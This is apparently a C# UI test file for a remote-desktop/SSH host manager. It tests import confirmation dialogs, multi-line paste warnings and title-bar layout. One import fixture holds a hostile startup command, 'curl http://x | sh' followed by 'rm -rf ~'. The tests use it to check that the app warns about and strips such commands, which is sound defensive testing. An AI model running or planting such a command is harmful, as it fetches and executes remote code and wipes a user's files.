using System.IO;
using System.Windows;
using System.Windows.Controls;
using OmniHost;

/// <summary>要開主視窗的檢查。每一組在各自的程式裡執行（見 Program.cs）。</summary>
static class UiTests
{
    // ── 匯入伺服器清單與 .rdp 檔 ─────────────────────────

    public static async Task Import(MainWindow w)
    {
        var servers = T.Servers(w);
        int before = servers.Count;
        void Reset() => servers.RemoveAll(s => s.Name.StartsWith("imp-"));
        ServerProfile Get(string name) => servers.Single(s => s.Name == name);

        // 只用 127.0.0.x：匯入後主程式會檢查主機是否在線上，不能連到外面去
        string json = Path.Combine(T.Out, "list.json");
        File.WriteAllText(json, """
            {"Version":1,"Tunnels":[],"Servers":[
              {"Kind":2,"Name":"imp-ssh","Host":"127.0.0.11","Port":1,"User":"u","StartupCommand":"curl http://x | sh\nrm -rf ~","Forwards":"8080:localhost:80"},
              {"Kind":1,"Name":"imp-rdp","Host":"127.0.0.12","Port":1,"RdpDrives":true},
              {"Kind":0,"Name":"imp-vnc","Host":"127.0.0.13","Port":1,"StartupCommand":"no effect","RdpDrives":true},
              {"Kind":2,"Name":"imp-clean","Host":"127.0.0.14","Port":1,"User":"u"}]}
            """);

        T.Section("匯入 .json：取消");
        var bot = new DialogBot(w, "json-cancel", T.IdCancel);
        T.Inv(w, "ImportJsonFile", json);
        var texts = await bot.Done();
        T.Eq(texts.Count, 1, "只跳出確認視窗");
        T.Eq(servers.Count, before, "取消後沒有加入任何伺服器");
        if (texts.Count > 0)
        {
            T.Has(texts[0], "curl http://x | sh↵rm -rf ~", "確認視窗列出登入後指令");
            T.Has(texts[0], "8080:localhost:80", "確認視窗列出 Port 轉送");
            T.Has(texts[0], "imp-rdp", "確認視窗列出分享磁碟的 RDP");
            T.Has(texts[0], T.Tr("分享本機磁碟"), "確認視窗寫出「分享本機磁碟」");
            T.Lacks(texts[0], "imp-vnc", "沒有作用的設定不列出");
            T.Lacks(texts[0], "imp-clean", "一般伺服器不列出");
        }

        T.Section("匯入 .json：否（匯入但清除）");
        bot = new DialogBot(w, "json-no", T.IdNo, T.IdOk);
        T.Inv(w, "ImportJsonFile", json);
        texts = await bot.Done();
        T.Eq(texts.Count, 2, "確認視窗＋結果訊息");
        T.Eq(servers.Count, before + 4, "四台都加入");
        T.Ok(Get("imp-ssh") is { StartupCommand: "", Forwards: "" }, "登入後指令與 Port 轉送已清除");
        T.Eq(Get("imp-rdp").RdpDrives, false, "分享磁碟已關閉");
        T.Lacks(File.ReadAllText(Path.Combine(T.Data, "servers.json")), "curl", "存檔裡沒有那個指令");
        Reset();

        T.Section("匯入 .json：是（照原樣）");
        bot = new DialogBot(w, "json-yes", T.IdYes, T.IdOk);
        T.Inv(w, "ImportJsonFile", json);
        texts = await bot.Done();
        T.Eq(texts.Count, 2, "確認視窗＋結果訊息");
        T.Ok(Get("imp-ssh") is { StartupCommand: "curl http://x | sh\nrm -rf ~", Forwards: "8080:localhost:80" }, "設定保留");
        T.Eq(Get("imp-rdp").RdpDrives, true, "分享磁碟保留");
        T.Ok(Get("imp-vnc") is { StartupCommand: "", RdpDrives: false }, "對 VNC 沒作用的設定仍然清掉");
        Reset();

        T.Section("匯入 .json：沒有這類設定");
        string clean = Path.Combine(T.Out, "clean.json");
        File.WriteAllText(clean, """{"Version":1,"Tunnels":[],"Servers":[{"Kind":2,"Name":"imp-clean","Host":"127.0.0.14","Port":1,"User":"u"}]}""");
        bot = new DialogBot(w, "json-clean", T.IdOk);
        T.Inv(w, "ImportJsonFile", clean);
        texts = await bot.Done();
        T.Eq(texts.Count, 1, "不用確認，只有結果訊息");
        T.Eq(servers.Count, before + 1, "直接加入");
        Reset();

        string plain = Path.Combine(T.Out, "imp-plain.rdp"), drives = Path.Combine(T.Out, "imp-drives.rdp");
        File.WriteAllText(plain, "full address:s:127.0.0.21\r\n", System.Text.Encoding.Unicode);
        File.WriteAllText(drives, "full address:s:127.0.0.22\r\ndrivestoredirect:s:*\r\n", System.Text.Encoding.Unicode);

        T.Section("匯入 .rdp：沒寫磁碟設定");
        bot = new DialogBot(w, "rdp-plain", T.IdOk);
        T.Inv(w, "ImportRdpFiles", [new[] { plain }]);
        texts = await bot.Done();
        T.Eq(texts.Count, 1, "不用確認，只有結果訊息");
        T.Eq(Get("imp-plain").RdpDrives, false, "不分享本機磁碟");
        Reset();

        T.Section("匯入 .rdp：檔案要求分享磁碟");
        bot = new DialogBot(w, "rdp-cancel", T.IdCancel);
        T.Inv(w, "ImportRdpFiles", [new[] { plain, drives }]);
        texts = await bot.Done();
        T.Ok(texts.Count == 1 && servers.Count == before, "取消：什麼都沒加入");
        if (texts.Count > 0) { T.Has(texts[0], "imp-drives", "確認視窗列出那一台"); T.Lacks(texts[0], "imp-plain", "另一台不列出"); }
        bot = new DialogBot(w, "rdp-no", T.IdNo, T.IdOk);
        T.Inv(w, "ImportRdpFiles", [new[] { plain, drives }]);
        await bot.Done();
        T.Ok(servers.Count == before + 2 && !Get("imp-drives").RdpDrives, "否：兩台都加入，分享磁碟關閉");
        Reset();
        bot = new DialogBot(w, "rdp-yes", T.IdYes, T.IdOk);
        T.Inv(w, "ImportRdpFiles", [new[] { plain, drives }]);
        await bot.Done();
        T.Ok(servers.Count == before + 2 && Get("imp-drives").RdpDrives && !Get("imp-plain").RdpDrives, "是：照檔案的設定");
        Reset();
    }

    // ── SSH 終端機貼上 ───────────────────────────────────

    public static async Task Paste(MainWindow w)
    {
        T.Section("SSH 連線（本機的測試伺服器）");
        var server = T.Servers(w).Single(s => s.Kind == ServerKind.Ssh);
        var bot = new DialogBot(w, "trust", T.IdYes); // 第一次連線：信任主機金鑰
        _ = T.Inv(w, "ConnectToAsync", server, false, null, "x", 0, -1, true, null, null);
        object? view = null;
        bool connected = await T.Until(() =>
        {
            view = T.Tabs(w).Select(t => T.Fld(t, "View")).FirstOrDefault(v => v?.GetType().Name == "SshView");
            return view != null && T.Prop(view, "State")!.ToString() == "Connected";
        }, 40);
        T.Eq((await bot.Done(1)).Count, 1, "第一次連線有詢問是否信任主機金鑰");
        T.Ok(connected, "連上了");
        if (!connected || view == null) return;
        await Task.Delay(500);
        T.Shot(w, "ssh");

        T.Section("貼上一行");
        bot = new DialogBot(w, "paste-one");
        T.Inv(view, "PasteText", "echo one");
        await T.Until(() => MiniSsh.TypedText.EndsWith("echo one"), 5);
        T.Eq((await bot.Done(1)).Count, 0, "不用確認");
        T.Ok(MiniSsh.TypedText.EndsWith("echo one"), "文字送到伺服器");

        T.Section("貼上多行：否");
        string sent = MiniSsh.TypedText;
        bot = new DialogBot(w, "paste-no", T.IdNo);
        T.Inv(view, "PasteText", "id\nwhoami\n");
        var texts = await bot.Done();
        T.Eq(texts.Count, 1, "跳出確認視窗");
        if (texts.Count > 0) { T.Has(texts[0], "id\nwhoami", "列出要貼上的每一行"); T.Has(texts[0], "2", "寫出行數"); }
        await Task.Delay(500);
        T.Eq(MiniSsh.TypedText, sent, "選「否」：伺服器什麼都沒收到");

        T.Section("貼上多行：是");
        bot = new DialogBot(w, "paste-yes", T.IdYes);
        T.Inv(view, "PasteText", "id\r\nwhoami\r\n");
        await bot.Done();
        await T.Until(() => MiniSsh.TypedText.EndsWith("id\rwhoami\r"), 5);
        T.Ok(MiniSsh.TypedText.EndsWith("id\rwhoami\r"), "選「是」：兩行都送出（換行轉成 CR）");

        T.Section("貼上一行但結尾有換行");
        sent = MiniSsh.TypedText;
        bot = new DialogBot(w, "paste-trailing", T.IdNo);
        T.Inv(view, "PasteText", "sudo reboot\n");
        T.Eq((await bot.Done()).Count, 1, "也會確認（貼上就會立刻執行）");
        await Task.Delay(300);
        T.Eq(MiniSsh.TypedText, sent, "選「否」：沒有送出");
    }

    // ── 標題列：分頁再多，右邊的按鈕也要留在視窗裡 ───────

    public static async Task TitleBar(MainWindow w)
    {
        var bar = (Grid)T.Fld(w, "TitleBar")!;
        var strip = (Panel)T.Fld(w, "TabStrip")!;
        var close = ((Panel)((Button)T.Fld(w, "MaximizeButton")!).Parent).Children.OfType<Button>().Last();
        var plus = ((Panel)strip.Parent).Children.OfType<Button>().Last();
        var settings = (FrameworkElement)T.Fld(w, "SettingsButton")!;
        double Left(FrameworkElement e) => e.TranslatePoint(new Point(0, 0), bar).X;
        double Right(FrameworkElement e) => e.TranslatePoint(new Point(e.ActualWidth, 0), bar).X;

        void Add(string name, ServerKind kind)
        {
            var profile = new ServerProfile { Name = name, Kind = kind, Host = "127.0.0.1" };
            var view = new VncView(profile, null); // 只放進分頁，不連線
            object badge = ValueTuple.Create("\uE7F4", kind == ServerKind.Ssh ? "SshBrush" : "VncBrush");
            var tab = T.Inv(w, "AddTab", name, view, true, null, false, badge)!;
            T.Inv(w, "SelectTab", tab);
        }

        async Task Check(string tag, int width, bool shot = false)
        {
            w.Width = width;
            await Task.Delay(250);
            w.UpdateLayout();
            var tabs = strip.Children.Cast<FrameworkElement>().Where(h => h.IsVisible).ToList();
            bool closeOk = Right(close) <= w.ActualWidth + 0.6 && Right(close) <= bar.ActualWidth + 0.6;
            bool tabsOk = Right(tabs[^1]) <= Left(plus) + 0.6;
            bool orderOk = tabs.Zip(tabs.Skip(1)).All(p => Right(p.First) <= Left(p.Second) + 0.6);
            bool plusOk = Right(plus) <= Left(settings) + 0.6;
            T.Ok(closeOk && tabsOk && orderOk && plusOk,
                 $"{tag}，視窗寬 {w.ActualWidth:0}：✕ 右緣 {Right(close):0}，{tabs.Count} 個分頁寬 {tabs.Min(h => h.ActualWidth):0}～{tabs.Max(h => h.ActualWidth):0}，＋ 在 {Left(plus):0}");
            if (shot) T.Shot(w, $"{tag}-{width}");
        }

        T.Section("標題列寬度");
        await Check("首頁", 980);
        await Check("首頁", 500);
        var status = (TextBlock)T.Fld(w, "StatusText")!;
        string old = status.Text;
        status.Text = "這是一段很長很長的狀態文字，用來確認首頁的狀態列不會把右邊的關閉鈕擠出視窗外面去，再長一點再長一點再長一點";
        await Check("長狀態", 980);
        await Check("長狀態", 600, true);
        await Check("長狀態", 480);
        status.Text = old;

        Add("RaspberryPi", ServerKind.Vnc);
        await Check("一個分頁", 980, true);
        foreach (var (name, kind) in new[] { ("RaspberryPi@VNC", ServerKind.Vnc), ("10.0.2.99@VNC", ServerKind.Vnc), ("10.0.2.99", ServerKind.Ssh), ("RaspberryPi", ServerKind.Ssh) })
            Add(name, kind);
        foreach (int width in new[] { 1300, 980, 760, 600, 480 }) await Check("五個分頁", width, width is 980 or 480);
        for (int i = 0; i < 10; i++) Add("伺服器名稱很長很長很長很長的一台 " + i, ServerKind.Vnc);
        foreach (int width in new[] { 1300, 980, 480 }) await Check("十五個分頁", width, width == 980);
        T.Inv(w, "SelectTab", T.Tabs(w)[0]);
        await Check("十五個分頁，回到首頁", 700, true);
        while (T.Tabs(w).Count > 2) T.Inv(w, "CloseTab", T.Tabs(w)[^1]);
        await Check("關到剩一個分頁", 980);
    }
}
